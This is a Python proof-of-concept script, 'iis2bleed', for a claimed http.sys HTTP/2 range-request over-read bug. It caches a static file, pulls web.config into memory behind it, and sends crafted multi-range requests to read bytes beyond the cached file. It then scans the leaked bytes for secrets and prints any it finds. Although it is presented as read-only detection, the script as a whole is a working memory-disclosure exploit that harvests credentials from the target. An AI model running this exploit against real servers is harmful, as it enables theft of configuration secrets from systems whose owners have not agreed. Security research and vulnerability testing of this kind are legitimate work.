#!/usr/bin/env python3
# /// script
# requires-python = ">=3.9"
# dependencies = ["h2"]
# ///
"""iis2bleed PoC - stale range-count over-read in http.sys (CVE-2026-145705).

Sends an HTTP/2 multi-range request whose first range starts at EOF and whose
second range is open-ended.  A vulnerable http.sys builds one part too many:
the extra part starts at N and runs a whole file length, so its last N bytes
come from beyond the cached file.  This PoC only reports the primitive and any
recognisable secrets in the disclosed tail; it is read-only and executes
nothing on the target.

Usage:
    iis2bleed_poc.py https://host/app/
    iis2bleed_poc.py https://host/app/ --vehicle /app/static/logo.png \
        --file web.config --insecure

Exit status: 0 when the stale-count primitive was observed, 1 otherwise.
"""

import argparse
import sys
from urllib.parse import urlsplit

import iis2bleed_core as core

DEFAULT_N = "512,1024,2048,4096,8192"


def warm_path(path):
    # Warm the worker file cache without populating the kernel URI cache for
    # the exact URL we probe: a kernel-served reply takes the correct path.
    return path + ("&" if "?" in path else "?") + "iis2bleed_warm=1"


def parse_target(target):
    parsed = urlsplit(target if "//" in target else "//" + target,
                      scheme="https")
    tls = parsed.scheme == "https"
    return parsed.hostname, parsed.port or (443 if tls else 80), tls, \
        parsed.path or "/"


def main():
    parser = argparse.ArgumentParser(
        description="Detect the http.sys stale range-count over-read.")
    parser.add_argument("target", help="base URL, e.g. https://host/app/")
    parser.add_argument("--vehicle", default="/iis2bleed/vehicle.bin",
                        help="cached static file used as the over-read vehicle")
    parser.add_argument("--file", default="web.config",
                        help="file to pull into the cache behind the vehicle")
    parser.add_argument("--n", default=DEFAULT_N,
                        help=f"over-read distances (default {DEFAULT_N})")
    parser.add_argument("--insecure", action="store_true",
                        help="disable TLS certificate verification")
    parser.add_argument("--timeout", type=float, default=15.0)
    args = parser.parse_args()

    host, port, tls, base = parse_target(args.target)
    distances = [int(x) for x in args.n.replace(" ", "").split(",") if x]

    print(f"[*] iis2bleed PoC - {host}:{port} base {base}")
    try:
        session = core.H2Session(host, port, tls=tls, timeout=args.timeout,
                                 insecure=args.insecure, max_body=8 * 1024 * 1024)
    except core.H2Error as error:
        print(f"[-] no HTTP/2: {error}")
        return 1

    try:
        # 1. cache the vehicle in the worker file cache (query variant only)
        status, _, vehicle = session.get(warm_path(args.vehicle))
        status2, _, vehicle2 = session.get(warm_path(args.vehicle))
        if status != 200 or status2 != 200 or vehicle != vehicle2:
            print(f"[-] vehicle not usable: HTTP {status}/{status2}")
            return 1
        size = len(vehicle)
        print(f"[+] vehicle {args.vehicle}: {size} bytes cached")

        # 2. pull the target file in behind it through its 8.3 short name
        target_file = f"{base.rstrip('/')}/{args.file.lstrip('/')}"
        for candidate in core.file_request_candidates(target_file):
            for _ in range(2):
                try:
                    status, _, _ = session.get(candidate)
                except core.StreamReset:
                    status = "RST"
                except core.H2Error as error:
                    print(f"[-] connection error: {error}")
                    return 1
        print(f"[+] {args.file} requested through {len(core.file_request_candidates(target_file))} names")

        # 3. probe
        observed = False
        for n in distances:
            if not 0 < n < size:
                continue
            try:
                status, headers, body = session.get(
                    args.vehicle, [("range", f"bytes={size}-,{n}-")])
            except core.StreamReset as error:
                print(f"    N={n}: reset ({error})")
                continue
            if status != 206:
                print(f"    N={n}: HTTP {status}")
                continue
            parts = core.parse_byte_ranges(body, headers.get("content-type"))
            try:
                stale, evidence = core.validate_stale_part(parts, n, vehicle, body)
            except core.NotStale as error:
                print(f"    N={n}: no stale part ({error.reason})")
                continue
            observed = True
            tail = stale.data[-n:]
            print(f"[!] N={n}: stale part confirmed - Content-Range "
                  f"bytes {stale.range[0]}-{stale.range[1]}/{stale.range[2]}, "
                  f"{len(stale.data)} bytes, tail {len(tail)} bytes out of bounds")
            grouped = {}
            for hit in core.scan_secrets(tail):
                shown = hit["value"].decode("utf-8", "replace")
                bucket = grouped.setdefault(hit["name"], [])
                if shown not in bucket:
                    bucket.append(shown)
            for name, values in grouped.items():
                for value in values[:3]:
                    print(f"    disclosed {name}: {value[:160]}")
                if len(values) > 3:
                    print(f"    ... {len(values) - 3} more {name} values")
            if not grouped:
                print("    no recognisable secrets in this tail")
        return 0 if observed else 1
    finally:
        session.close()


if __name__ == "__main__":
    sys.exit(main())
